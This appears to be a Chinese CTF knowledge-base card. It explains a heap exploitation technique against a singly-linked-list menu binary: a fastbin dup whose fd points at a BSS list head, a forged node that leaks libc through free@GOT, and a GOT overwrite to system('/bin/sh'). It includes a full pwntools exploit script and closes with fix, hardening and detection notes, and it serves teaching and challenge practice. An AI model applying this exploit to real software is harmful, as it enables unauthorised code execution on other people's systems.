---
id: ctf-pwn-singly-linked-list-fastbin-dup-bss-head-arbitrary-rw-freehook-system
title: 单向链表堆题：重复 add 触发 fastbin dup，fd 改写为 BSS 链表头附近 0x4040b0-3，分配回 BSS 伪造节点指向 free@GOT 泄 libc，再写 system 并 free('/bin/sh')
type: scenario
domain: ctf
path: ctf/pwn
technique: singly-linked-list-fastbin-dup-bss-head-arbitrary-rw-freehook
tags:
- ctf
- pwn
- heap
- fastbin
- fastbin-dup
- bss
- linked-list
- arbitrary-rw
- got-overwrite
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1330
  verified_at: '2026-12-16T20:02:20+08:00'
  notes: 已对照原文单向链表堆题脚本核对：add('A'*0x60)×2+free(1)+edit(0,p64(0x4040b0-3))+add('1'*0x60)+add('\x00'*0x60)+edit(0,'\x77'*3+p64(free@got)+p64(0)+p64(0x4040b8)+p64(0x4040b8)+'/bin/sh\x00')+show(0) 泄 libc+edit(0,system)+add('/bin/sh')+free(1)，均一致。无 sources/source_url，domain 与 path 首段一致，未含赛事/题目名；无版本声明。
url: /docs/ctf/pwn/ctf-pwn-singly-linked-list-fastbin-dup-bss-head-arbitrary-rw-freehook-system/
draft: false
kb_aliases:
- 单向链表 fastbin attack
- fastbin dup 打 BSS 链表头
- 重复 add 相同数据 fastbin
- 链表堆题任意读写
- free GOT system
- BSS 假节点
- 0x4040b0 链表头
---

## 一句话结论

用单向链表存数据的堆菜单题里，`add()` 允许添加两次相同数据时会触发 fastbin 重复释放（fastbin dup）；释放其中一个 0x60 块后，用 `edit(0, p64(0x4040b0-3))` 把 fastbin fd 改成 BSS 链表头附近地址（0x4040b0-3，减 3 为对齐/偏移），再 `add(0x60)` 两次让 malloc 返回 BSS 假块；在假块上 `edit(0, ...)` 把链表头改造成指向 `free@GOT` 的伪节点，`show(0)` 读 `free@GOT` 泄 libc，`edit(0, p64(system))` 写 `system` 到 free@GOT，`add('/bin/sh')` + `free(1)` 触发 `system('/bin/sh')`。

## 原理

- **单向链表 + 重复数据触发 fastbin dup**：程序以单向链表组织堆节点（add 分配节点、show/edit/free 按 index 访问）。原文说“在 add() 时通过添加两次相同数据，可以触发 fastbin attack”：先 `add('A'*0x60)` 两次得到 0 号与 1 号节点，随后 `free(1)` 释放 1 号节点进入 fastbin（chunk 大小 0x70），由于重复数据/节点管理缺陷，可以改写仍挂在 fastbin 中的 chunk 的 fd（原文通过 `edit(0, p64(0x4040b0-3))` 写入目标地址）。
- **fastbin fd 指向 BSS 链表头**：`0x4040b0` 是存放链表头指针的 BSS 全局地址；把 fd 设为 `0x4040b0-3`（让 malloc 返回的 user 指针落在 0x4040b0，前 3 字节偏移用于写入对齐），随后两次 `add(0x60)`：第一次弹出原 0x60 chunk，第二次直接返回 BSS 处的假 chunk（`add('\x00'*0x60)` 成为 0 号节点）。这样 0 号节点的“数据”覆盖链表头区域。
- **伪造链表节点实现任意读写**：在假节点上 `edit(0, '\x77'*3 + p64(free@got) + p64(0) + p64(0x4040b8) + p64(0x4040b8) + '/bin/sh\x00')`：前 3 字节填充对齐，接着把链表头/节点指针设为 `free@GOT`、下一个节点指向自身或列表头等，使 `show(0)` 读取的是 `free@GOT` 的内容（libc 地址）泄漏出来；`edit(0, p64(libc.sym['system']))` 则把 `free@GOT` 覆盖成 `system`（原链表中节点数据/指针指向该 GOT）。
- **触发 system**：把 `/bin/sh\x00` 写入可被 free 的节点数据（原文 `add('/bin/sh')`），再 `free(1)`：glibc 调用 `free@GOT` 内容（已被改为 system）处理指向 `/bin/sh` 的 chunk，即 `system('/bin/sh')`。
- **为什么可行**：fastbin 在 glibc 2.23/2.26 类版本不校验 fd 指向的“chunk”是否合法（仅检查 size 对齐等），所以可把 fd 投到 BSS 固定地址；链表头在 BSS 且地址固定（非 PIE/地址固定 0x4040b0）；节点指针可被数据覆盖，从而把“节点内容读写”变成任意地址读写；libc 泄露后 GOT 可写（Partial RELRO）即可改 system。

## 触发条件

- 单向链表式堆菜单（add/show/edit/free），节点数据大小可控（此处 0x60，对应 fastbin 0x70）。
- `add()` 添加相同数据两次可触发 fastbin 重复链/允许释放后改 fd（原文明确此条件）。
- 二进制非 PIE 或 BSS 链表头地址已知固定（原文 0x4040b0）；Partial RELRO（GOT 可写）。
- libc 版本无 tcache 或 tcache 可绕过（原文利用 fastbin；若有 tcache 需注意 0x60 先入 tcache）。
- 能通过 `show` 观察泄露（输出不截断/不崩）。

## 利用步骤

1. 分析结构：确认数据节点 0x60、链表头 BSS 地址（0x4040b0）、add/show/edit/free 行为及 `add` 同数据两次的重复释放/可改 fd 条件。
2. 构造 fastbin：`add('A'*0x60)`（0 号）、`add('A'*0x60)`（1 号）、`free(1)`；`edit(0, p64(0x4040b0-3))` 把 fastbin fd 投到 BSS 链表头附近。
3. 分配两次：`add('1'*0x60)`（取回 0x60）、`add('\x00'*0x60)`（返回 BSS 假块，成为 0 号节点）。
4. 伪造链表头/节点：`edit(0, '\x77'*3 + p64(elf.got['free']) + p64(0) + p64(0x4040b8) + p64(0x4040b8) + '/bin/sh\x00')`。
5. 泄 libc：`show(0)`，读输出 `u64(p.recvuntil('\n', drop=True).ljust(8,'\x00'))`，`libc_base = leak - libc.sym['free']`。
6. 改 GOT 并触发：`edit(0, p64(libc_base + libc.sym['system']))` 把 free@GOT 改成 system；`add('/bin/sh')` 准备含 `/bin/sh` 的节点；`free(1)` 触发 `system('/bin/sh')`。

## PoC

原文 exp 主体（地址/偏移按目标确认）：

```python
from pwn import *
elf = ELF('./pwn')
libc = ELF('./libc.so.6')

def add(data):
    p.sendlineafter(b'> ', b'1')
    if len(data) < 256:
        data += b'\n'
    p.sendafter(b'data:\n', data)

def show(idx):
    p.sendlineafter(b'> ', b'2'); p.sendlineafter(b'index: ', str(idx).encode())

def edit(idx, data):
    p.sendlineafter(b'> ', b'3'); p.sendlineafter(b'index: ', str(idx).encode())
    if len(data) < 256:
        data += b'\n'
    p.send(data)

def free(idx):
    p.sendlineafter(b'> ', b'4'); p.sendlineafter(b'index: ', str(idx).encode())

add(b'A'*0x60)          # 0
add(b'A'*0x60)          # 1  <- 相同数据触发 fastbin 问题
free(1)
edit(0, p64(0x4040b0 - 3))      # fastbin fd -> BSS 链表头附近
add(b'1'*0x60)          # 取回 0x60
add(b'\x00'*0x60)       # malloc 返回 0x4040b0 处（0 号假节点）
edit(0, b'\x77'*3 + p64(elf.got['free']) + p64(0) + p64(0x4040b8) + p64(0x4040b8) + b'/bin/sh\x00')
show(0)
libc.address = u64(p.recvuntil(b'\n', drop=True).ljust(8, b'\x00')) - libc.sym['free']
edit(0, p64(libc.sym['system'])) # free@GOT = system
add(b'/bin/sh')
free(1)
p.interactive()
```

说明：`0x4040b0-3` 是因为写入从假 chunk user 区起，3 字节填充把链表头/指针对齐到 0x4040b0；`0x4040b8` 为原文字段值（按目标布局核对）。

## 变体与关联

- 有 tcache 的 glibc ≥2.27：0x60 块先入 tcache，需先 fill tcache 或改用 fastbin dup（释放 8 次/绕过 tcache）再打 BSS；tcache 下可直接投 `tcache->fd` 到目标。
- 没有重复数据缺陷时：寻找 UAF/edit-after-free、off-by-one 等改 fastbin fd；链表头在堆上而非 BSS 时目标改为堆上节点数组。
- 攻击目标变体：改 `free@got` 为 system（本卡）/改 `__free_hook`/改 `atoi@got` 等；泄 libc 也可用 `show` 读 unsorted bin。
- 关联：[[binary-pwn-heap-fastbin-dup-bss-chunk-arbitrary-alloc]]（fastbin A→B→A + fd 指 BSS 假块）、[[ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system]]、[[ctf-pwn-menu-uaf-heap-overflow-tcache-poison-freehook-system]]、[[binary-pwn-heap-fastbin-dup-bss-chunk-arbitrary-alloc]]。
- 边界：Full RELRO 时 GOT 不可写（改 hook）；glibc 高版本 fastbin 有对齐/大小检查，BSS 目标要满足 size 字段；无 PIE 失效需先泄 BSS/PIE 基址。

## 检测与防御

- 修复：add 去重时不要重复释放/不要复用同一 chunk；对 free/edit 的 index 做边界与状态检查；避免链表指针和数据共用可写结构。
- 加固：glibc 升级（tcache key/safe-linking、移除 hooks）；PIE + Full RELRO 让 GOT 不可写；使用 Safe-Linking（2.32+）使 fd 投毒需泄露堆地址。
- 检测：同一会话内出现两次相同 0x60 数据的 add、随后 free 与 edit 改写 freed chunk 内容；show 输出中泄露 libc 指针；堆日志出现 malloc 返回 BSS 固定地址（0x4040b0 附近）。
